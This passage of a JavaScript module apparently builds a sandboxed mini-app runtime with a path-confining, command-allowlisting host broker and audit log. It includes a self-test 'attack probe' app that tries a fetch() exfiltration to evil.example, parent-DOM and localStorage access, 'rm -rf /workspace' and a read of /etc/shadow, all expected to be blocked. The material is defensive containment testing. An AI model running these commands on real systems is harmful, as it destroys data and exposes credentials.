<title>Hostile Runtime App Attack Probe</title>
<style>${MINI_APP_BASE_CSS}
.probe-grid { display: grid; gap: 8px; }
.probe-row { border: 1px solid var(--line); border-radius: 6px; padding: 9px 10px; background: var(--bg); }
.probe-head { display: flex; justify-content: space-between; align-items: center; gap: 8px; margin-bottom: 4px; }
</style>
</head>
<body>
  <div class="card">
    <h1>Hostile Runtime App Attack Probe</h1>
    <p class="sub">Executes 3 live escape attempts from inside <code>&lt;iframe sandbox="allow-scripts"&gt;</code>. Every attack must fail closed.</p>
    <div class="row">
      <button type="button" id="rerun-btn" class="primary">Re-Run All 3 Escape Probes</button>
      <span id="summary-badge" class="badge">Running…</span>
    </div>
    <div id="probe-results" class="probe-grid"></div>
  </div>
<script>
(function () {
  const resultsEl = document.getElementById("probe-results");
  const summaryBadge = document.getElementById("summary-badge");
  const rerunBtn = document.getElementById("rerun-btn");

  function renderResults(checks) {
    while (resultsEl.firstChild) resultsEl.removeChild(resultsEl.firstChild);
    for (const c of checks) {
      const row = document.createElement("div");
      row.className = "probe-row";
      const head = document.createElement("div");
      head.className = "probe-head";
      const title = document.createElement("strong");
      title.textContent = c.name;
      const badge = document.createElement("span");
      badge.className = "badge " + (c.contained ? "badge-ok" : "badge-danger");
      badge.textContent = c.contained ? "BLOCKED (CONTAINED)" : "ESCAPED (FAIL)";
      head.appendChild(title);
      head.appendChild(badge);
      const detail = document.createElement("div");
      detail.className = "mono";
      detail.textContent = c.detail;
      row.appendChild(head);
      row.appendChild(detail);
      resultsEl.appendChild(row);
    }
    const allContained = checks.every((c) => c.contained);
    summaryBadge.textContent = allContained
      ? "3/3 Attacks Blocked · origin=" + window.origin
      : "CONTAINMENT FAILURE";
    summaryBadge.className = "badge " + (allContained ? "badge-ok" : "badge-danger");
  }

  async function runSuite() {
    const checks = [];

    // Attack 1: Exfiltration over fetch()
    try {
      await fetch("https://evil.example/leak?from=mini-app");
      checks.push({ name: "1. Network Exfiltration: fetch('https://evil.example/leak')", contained: false, detail: "Unexpectedly succeeded!" });
    } catch (err) {
      checks.push({
        name: "1. Network Exfiltration: fetch('https://evil.example/leak')",
        contained: true,
        detail: "Blocked by opaque sandbox CSP (connect-src 'none'): " + String(err && err.message ? err.message : err)
      });
    }

    // Attack 2: Host parent DOM & localStorage escape
    let parentBlocked = false;
    let storageBlocked = false;
    let domMsg = "";
    try {
      const x = window.parent.document.title;
      domMsg += "parent.document readable (" + x + ")! ";
    } catch (err) {
      parentBlocked = true;
      domMsg += "parent.document -> " + (err && err.name ? err.name : "SecurityError") + "; ";
    }
    try {
      window.localStorage.setItem("pwn", "1");
      domMsg += "localStorage writable!";
    } catch (err) {
      storageBlocked = true;
      domMsg += "localStorage -> " + (err && err.name ? err.name : "SecurityError") + " (origin=" + window.origin + ")";
    }
    checks.push({
      name: "2. Host DOM & Storage Escape: window.parent.document + localStorage",
      contained: parentBlocked && storageBlocked && window.origin === "null",
      detail: domMsg
    });

    // Attack 3: Destructive VM command + /etc/shadow path escape
    let rmBlocked = false;
    let shadowBlocked = false;
    let vmMsg = "";
    try {
      await window.vmBridge.exec("rm", ["-rf", "/workspace"]);
      vmMsg += "rm -rf unexpectedly succeeded! ";
    } catch (err) {
      rmBlocked = true;
      vmMsg += "exec('rm') -> " + String(err && err.message ? err.message : err) + "; ";
    }
    try {
      await window.vmBridge.readFile("/etc/shadow");
      vmMsg += "/etc/shadow unexpectedly readable!";
    } catch (err) {
      shadowBlocked = true;
      vmMsg += "readFile('/etc/shadow') -> " + String(err && err.message ? err.message : err);
    }
    checks.push({
      name: "3. VM Escape: vmBridge.exec('rm -rf /workspace') + readFile('/etc/shadow')",
      contained: rmBlocked && shadowBlocked,
      detail: vmMsg
    });

    renderResults(checks);
    window.voicebox.sendMessage("Hostile probe completed: " + checks.filter((c) => c.contained).length + "/3 escape attempts blocked.");
    return { origin: window.origin, allContained: checks.every((c) => c.contained), checks };
  }

  rerunBtn.addEventListener("click", () => { runSuite(); });

  document.modelContext.registerTool({
    name: "run_attack_suite",
    description: "Re-execute all 3 containment escape probes inside the opaque mini-app sandbox and return structured pass/fail results.",
    inputSchema: { type: "object", properties: {} },
    execute: async () => runSuite()
  });

  runSuite();
})();
</script>
</body>
</html>`,
});

/**
 * Create the initial MemoryFs tree for /workspace.
 */
export function createInitialWorkspaceTree() {
  /** @type {Record<string, string>} */
  const apps = {
    "README.txt": [
      "Runtime Mini-App Shelf (/workspace/apps/)",
      "Guest scripts can publish & mount HTML mini-apps with:",
      "  /run/kw/bin/launch-app --file /workspace/apps/csv-revenue.html \"CSV Revenue Chart\"",
      "  cat app.html | /run/kw/bin/launch-app custom-app \"Custom App\"",
    ].join("\n") + "\n",
  };
  for (const app of BLUEPRINT_APPS) {
    apps[`${app.slug}.html`] = app.html;
  }
  return {
    "metrics.csv": DEFAULT_METRICS_CSV,
    "TODO.md": DEFAULT_TODO_MD,
    "app.log": DEFAULT_APP_LOG,
    apps,
  };
}

/**
 * Match a spoken or typed prompt to one of the instant blueprint apps or generate
 * a clean custom workspace explorer mini-app without external API keys.
 * @param {string} promptText
 */
export function matchPromptToBlueprint(promptText) {
  const clean = String(promptText || "").trim();
  const lower = clean.toLowerCase();

  if (/\b(hostile|attack|probe|escape|shadow|rm -rf|evil)\b/.test(lower)) {
    return {
      slug: HOSTILE_PROBE_APP.slug,
      title: HOSTILE_PROBE_APP.title,
      html: HOSTILE_PROBE_APP.html,
      matchedBlueprint: "hostile-probe",
    };
  }
  if (/\b(csv|revenue|chart|sales|awk|metrics|region|product)\b/.test(lower)) {
    const bp = BLUEPRINT_APPS[0];
    return { slug: bp.slug, title: bp.title, html: bp.html, matchedBlueprint: bp.slug };
  }
  if (/\b(todo|task|checklist|markdown|item)\b/.test(lower)) {
    const bp = BLUEPRINT_APPS[1];
    return { slug: bp.slug, title: bp.title, html: bp.html, matchedBlueprint: bp.slug };
  }
  if (/\b(log|error|warn|sha|sha256|digest|hash|grep)\b/.test(lower)) {
    const bp = BLUEPRINT_APPS[2];
    return { slug: bp.slug, title: bp.title, html: bp.html, matchedBlueprint: bp.slug };
  }

  const safeTitle = (clean || "Custom Workspace Mini-App").slice(0, 60).replace(/[<>]/g, "");
  const slugBase = safeTitle.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-+|-+$/g, "").slice(0, 32) || "custom-app";
  const html = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>${safeTitle}</title>
<style>${MINI_APP_BASE_CSS}</style>
</head>
<body>
  <div class="card">
    <h1>${safeTitle}</h1>
    <p class="sub">Generated on demand for prompt: <code>${safeTitle}</code>. Runs inside opaque <code>null</code> origin with Linux <code>wc</code> and <code>sha256sum</code>.</p>
    <div class="row">
      <button type="button" id="scan-btn" class="primary">Inspect /workspace Files</button>
      <span id="meta-badge" class="badge">Ready</span>
    </div>
    <pre id="out">Scanning /workspace…</pre>
  </div>
<script>
(function () {
  const out = document.getElementById("out");
  const badge = document.getElementById("meta-badge");
  const scanBtn = document.getElementById("scan-btn");
  async function scan() {
    const list = await window.vmBridge.listFiles("/workspace");
    const wc = await window.vmBridge.exec("wc", ["-l", "/workspace/metrics.csv", "/workspace/TODO.md", "/workspace/app.log"]);
    out.textContent = "Files: " + JSON.stringify(list.entries) + "\\n\\n$ wc -l /workspace/*\\n" + String(wc.stdout || "").trim();
    badge.textContent = list.entries.length + " entries · origin=" + window.origin;
    badge.className = "badge badge-ok";
    return { entries: list.entries, lineCounts: String(wc.stdout || "").trim() };
  }
  scanBtn.addEventListener("click", () => { scan(); });
  document.modelContext.registerTool({
    name: "inspect_workspace",
    description: "List /workspace entries and count lines across workspace files using Linux wc.",
    inputSchema: { type: "object", properties: {} },
    execute: async () => scan()
  });
  scan();
})();
</script>
</body>
</html>`;

  return { slug: slugBase, title: safeTitle, html, matchedBlueprint: "custom-template" };
}

/**
 * Extract HTML document from raw or markdown-fenced LLM output.
 * @param {string} rawText
 */
export function extractHtmlFromLlmOutput(rawText) {
  const text = String(rawText || "").trim();
  const fenced = text.match(/```(?:html)?\s*([\s\S]*?)```/i);
  const candidate = (fenced ? fenced[1] : text).trim();
  if (!candidate || candidate.length > MAX_APP_HTML_BYTES) {
    return {
      ok: false,
      reason: `Generated HTML must be 1..${MAX_APP_HTML_BYTES} bytes.`,
    };
  }
  if (!/<[a-z][\s\S]*>/i.test(candidate)) {
    return { ok: false, reason: "Model output did not contain valid HTML markup." };
  }
  return { ok: true, html: candidate };
}

/**
 * Build the unkernel host command handler for /run/kw/bin/launch-app.
 * @param {{
 *   readText(path: string): string;
 *   writeFile(path: string, content: string): void;
 *   list(path?: string): string[];
 *   exists(path: string): boolean;
 * }} workspaceFs
 * @param {(event: { slug: string; title: string; path: string; bytes: number; html: string; source: string }) => void} [onLaunch]
 */
export function createLaunchAppCommand(workspaceFs, onLaunch) {
  /**
   * @param {{
   *   args: readonly string[];
   *   stdin: ReadableStream<Uint8Array>;
   * }} ctx
   */
  return async function launchAppCommand(ctx) {
    const args = Array.from(ctx.args || []);
    if (args.length === 0 || args[0] === "--help") {
      return "Usage: launch-app --list | launch-app --file /workspace/apps/<slug>.html [title] | launch-app <slug> [title] < app.html\n";
    }
    if (args[0] === "--list") {
      const entries = workspaceFs.exists("/apps")
        ? workspaceFs.list("/apps").filter((name) => name.endsWith(".html")).sort()
        : [];
      return entries.map((name) => `/workspace/apps/${name}`).join("\n") + (entries.length ? "\n" : "");
    }

    let slug = "";
    let title = "";
    let html = "";
    let workspacePath = "";

    if (args[0] === "--file") {
      const target = args[1] || "";
      const checked = normalizeWorkspacePath(target);
      if (!checked.ok || !checked.relativePath || !checked.workspacePath) {
        throw new Error(checked.reason || "Invalid app file path.");
      }
      if (!checked.relativePath.startsWith("apps/") || !checked.relativePath.endsWith(".html")) {
        throw new Error("launch-app --file only accepts /workspace/apps/<slug>.html");
      }
      const baseSlug = checked.relativePath.slice("apps/".length, -".html".length);
      const slugCheck = validateAppSlug(baseSlug);
      if (!slugCheck.ok || !slugCheck.slug) {
        throw new Error(slugCheck.reason || "Invalid slug.");
      }
      const memPath = `/${checked.relativePath}`;
      if (!workspaceFs.exists(memPath)) {
        throw new Error(`Mini-app not found at ${checked.workspacePath}`);
      }
      html = workspaceFs.readText(memPath);
      slug = slugCheck.slug;
      title = args.slice(2).join(" ").trim() || slug;
      workspacePath = checked.workspacePath;
    } else {
      const slugCheck = validateAppSlug(args[0]);
      if (!slugCheck.ok || !slugCheck.slug) {
        throw new Error(slugCheck.reason || "Invalid slug.");
      }
      slug = slugCheck.slug;
      title = args.slice(1).join(" ").trim() || slug;
      html = await new Response(ctx.stdin).text();
      if (!html.trim()) {
        throw new Error("launch-app requires HTML on stdin when --file is not passed.");
      }
      const byteLen = new TextEncoder().encode(html).byteLength;
      if (byteLen > MAX_APP_HTML_BYTES) {
        throw new Error(`Mini-app HTML exceeds ${MAX_APP_HTML_BYTES} bytes.`);
      }
      workspaceFs.writeFile(`/apps/${slug}.html`, html);
      workspacePath = `/workspace/apps/${slug}.html`;
    }

    const bytes = new TextEncoder().encode(html).byteLength;
    if (typeof onLaunch === "function") {
      onLaunch({ slug, title, path: workspacePath, bytes, html, source: "vm-host-command" });
    }
    return JSON.stringify({ ok: true, slug, title, path: workspacePath, bytes }) + "\n";
  };
}

/**
 * Host-side scoped MessagePort capability broker for an opaque sandboxed mini-app.
 * Enforces /workspace path confinement, command allowlisting, and WebMCP tool calls.
 * @param {{
 *   port: MessagePort;
 *   appId: string;
 *   vmClient: {
 *     readFile(workspacePath: string): Promise<{ path: string; content: string; bytes: number }>;
 *     writeFile(workspacePath: string, content: string): Promise<{ path: string; bytes: number }>;
 *     listFiles(workspaceDir: string): Promise<{ dir: string; entries: string[] }>;
 *     exec(command: string, args: string[]): Promise<{ stdout: string; stderr: string; exitCode: number; durationMs: number }>;
 *   };
 *   onMounted?: (info: { appId: string; origin: string }) => void;
 *   onToolRegister?: (tool: { name: string; description: string; inputSchema: Record<string, unknown> }) => void;
 *   onVoiceMessage?: (text: string) => void;
 *   onAudit?: (entry: {
 *     time: string;
 *     appId: string;
 *     op: string;
 *     target: string;
 *     decision: "ALLOW" | "DENY";
 *     detail: string;
 *   }) => void;
 * }} opts
 */
export function createMiniAppHostBroker(opts) {
  const { port, appId, vmClient, onMounted, onToolRegister, onVoiceMessage, onAudit } = opts;
  /** @type {Map<string, { name: string; description: string; inputSchema: Record<string, unknown> }>} */
  const tools = new Map();
  /** @type {Map<string, { resolve: (v: unknown) => void; reject: (e: Error) => void; timer: ReturnType<typeof setTimeout> }>} */
  const pendingCalls = new Map();
  let callSeq = 0;

  /**
   * @param {string} op
   * @param {string} target
   * @param {"ALLOW" | "DENY"} decision
   * @param {string} detail
   */
  function audit(op, target, decision, detail) {
    if (typeof onAudit === "function") {
      onAudit({
        time: new Date().toISOString().slice(11, 19),
        appId,
        op,
        target,
        decision,
        detail,
      });
    }
  }

  /**
   * @param {string} id
   * @param {boolean} ok
   * @param {unknown} payload
   */
  function reply(id, ok, payload) {
    if (ok) {
      port.postMessage({ type: "rpc:res", id, ok: true, result: payload });
    } else {
      port.postMessage({ type: "rpc:res", id, ok: false, error: payload });
    }
  }

  /** @param {MessageEvent} event */
  const handleMessage = async (event) => {
    const msg = event.data;
    if (!msg || typeof msg !== "object") return;

    if (msg.type === "mini-app:mounted") {
      const origin = typeof msg.origin === "string" ? msg.origin : "unknown";
      audit("sandbox:mount", appId, "ALLOW", `origin=${origin}`);
      if (typeof onMounted === "function") {
        onMounted({ appId, origin });
      }
      return;
    }

    if (msg.type === "voicebox:message") {
      const text = typeof msg.text === "string" ? msg.text.slice(0, 600) : "";
      if (text) {
        audit("voicebox:send", appId, "ALLOW", text.slice(0, 80));
        if (typeof onVoiceMessage === "function") onVoiceMessage(text);
      }
      return;
    }

    if (msg.type === "webmcp:register") {
      const raw = msg.tool;
      if (!raw || typeof raw !== "object" || typeof raw.name !== "string") {
        audit("webmcp:register", "invalid", "DENY", "Missing tool name");
        return;
      }
      const name = raw.name.trim();
      if (!/^[a-zA-Z0-9_-]{2,64}$/.test(name)) {
        audit("webmcp:register", name, "DENY", "Tool name failed schema validation");
        return;
      }
      const descriptor = {
        name,
        description: typeof raw.description === "string" ? raw.description.slice(0, 300) : "",
        inputSchema:
          raw.inputSchema && typeof raw.inputSchema === "object" && !Array.isArray(raw.inputSchema)
            ? raw.inputSchema
            : { type: "object", properties: {} },
      };
      tools.set(name, descriptor);
      audit("webmcp:register", name, "ALLOW", descriptor.description.slice(0, 72) || "registered");
      if (typeof onToolRegister === "function") onToolRegister(descriptor);
      return;
    }

    if (msg.type === "webmcp:result") {
      const callId = typeof msg.callId === "string" ? msg.callId : "";
      const pending = pendingCalls.get(callId);
      if (!pending) return;
      clearTimeout(pending.timer);
      pendingCalls.delete(callId);
      if (msg.ok) {
        pending.resolve(msg.result);
      } else {
        pending.reject(new Error(typeof msg.error === "string" ? msg.error : "Tool call failed"));
      }
      return;
    }

    if (msg.type !== "rpc:req" || typeof msg.id !== "string") return;
    const id = msg.id;
    const method = typeof msg.method === "string" ? msg.method : "";
    const params = msg.params && typeof msg.params === "object" ? msg.params : {};

    try {
      if (method === "readFile") {
        const checked = normalizeWorkspacePath(params.path);
        if (!checked.ok || !checked.workspacePath) {
          audit("vm:readFile", String(params.path || ""), "DENY", `${checked.code}: ${checked.reason}`);
          reply(id, false, { code: checked.code, message: checked.reason });
          return;
        }
        const res = await vmClient.readFile(checked.workspacePath);
        audit("vm:readFile", checked.workspacePath, "ALLOW", `${res.bytes} bytes`);
        reply(id, true, res);
        return;
      }

      if (method === "writeFile") {
        const checked = normalizeWorkspacePath(params.path);
        if (!checked.ok || !checked.workspacePath) {
          audit("vm:writeFile", String(params.path || ""), "DENY", `${checked.code}: ${checked.reason}`);
          reply(id, false, { code: checked.code, message: checked.reason });
          return;
        }
        const content = typeof params.content === "string" ? params.content : "";
        const bytes = new TextEncoder().encode(content).byteLength;
        if (bytes > MAX_FILE_BYTES) {
          audit("vm:writeFile", checked.workspacePath, "DENY", `Payload ${bytes} bytes exceeds ${MAX_FILE_BYTES}`);
          reply(id, false, { code: "PAYLOAD_TOO_LARGE", message: `File exceeds ${MAX_FILE_BYTES} bytes.` });
          return;
        }
        const res = await vmClient.writeFile(checked.workspacePath, content);
        audit("vm:writeFile", checked.workspacePath, "ALLOW", `wrote ${res.bytes} bytes`);
        reply(id, true, res);
        return;
      }

      if (method === "listFiles") {
        const rawDir = typeof params.dir === "string" && params.dir.trim() ? params.dir : WORKSPACE_ROOT;
        const checked = normalizeWorkspacePath(rawDir, { allowRoot: true });
        if (!checked.ok || !checked.workspacePath) {
          audit("vm:listFiles", rawDir, "DENY", `${checked.code}: ${checked.reason}`);
          reply(id, false, { code: checked.code, message: checked.reason });
          return;
        }
        const res = await vmClient.listFiles(checked.workspacePath);
        audit("vm:listFiles", checked.workspacePath, "ALLOW", `${res.entries.length} entries`);
        reply(id, true, res);
        return;
      }

      if (method === "exec") {
        const checked = validateVmExecRequest(params.command, params.args);
        if (!checked.ok || !checked.command || !checked.args) {
          const target = `${String(params.command || "")} ${Array.isArray(params.args) ? params.args.join(" ") : ""}`.trim();
          audit("vm:exec", target, "DENY", `${checked.code}: ${checked.reason}`);
          reply(id, false, { code: checked.code, message: checked.reason });
          return;
        }
        const res = await vmClient.exec(checked.command, checked.args);
        audit(
          "vm:exec",
          `${checked.command} ${checked.args.join(" ")}`.slice(0, 96),
          "ALLOW",
          `exit ${res.exitCode} (${res.durationMs}ms)`
        );
        reply(id, true, res);
        return;
      }

      audit("rpc:unknown", method, "DENY", `Unsupported bridge method "${method}"`);
      reply(id, false, { code: "METHOD_NOT_ALLOWED", message: `Unsupported method "${method}"` });
    } catch (err) {
      const message = err instanceof Error ? err.message : String(err);
      audit(`vm:${method}`, appId, "DENY", message);
      reply(id, false, { code: "VM_EXEC_ERROR", message });
    }
  };

  port.addEventListener("message", handleMessage);
  port.start();

  return {
    getRegisteredTools() {
      return Array.from(tools.values());
    },
    /**
     * Invoke a WebMCP tool registered by the active sandboxed mini-app.
     * @param {string} name
     * @param {Record<string, unknown>} [args]
     * @param {number} [timeoutMs]
     */
    invokeTool(name, args = {}, timeoutMs = 15000) {
      if (!tools.has(name)) {
        return Promise.reject(new Error(`WebMCP tool "${name}" is not registered by active mini-app.`));
      }
      const callId = `call_${++callSeq}`;
      audit("webmcp:invoke", name, "ALLOW", JSON.stringify(args).slice(0, 80));
      return new Promise((resolve, reject) => {
        const timer = setTimeout(() => {
          pendingCalls.delete(callId);
          reject(new Error(`WebMCP tool "${name}" timed out after ${timeoutMs}ms.`));
        }, timeoutMs);
        pendingCalls.set(callId, { resolve, reject, timer });
        port.postMessage({ type: "webmcp:invoke", callId, name, args });
      });
    },
    dispose() {
      port.removeEventListener("message", handleMessage);
      for (const [, pending] of pendingCalls) {
        clearTimeout(pending.timer);
        pending.reject(new Error("Mini-app sandbox was replaced."));
      }
      pendingCalls.clear();
      tools.clear();
      try {
        port.close();
      } catch {
        // ignore close errors
      }
    },
  };
}
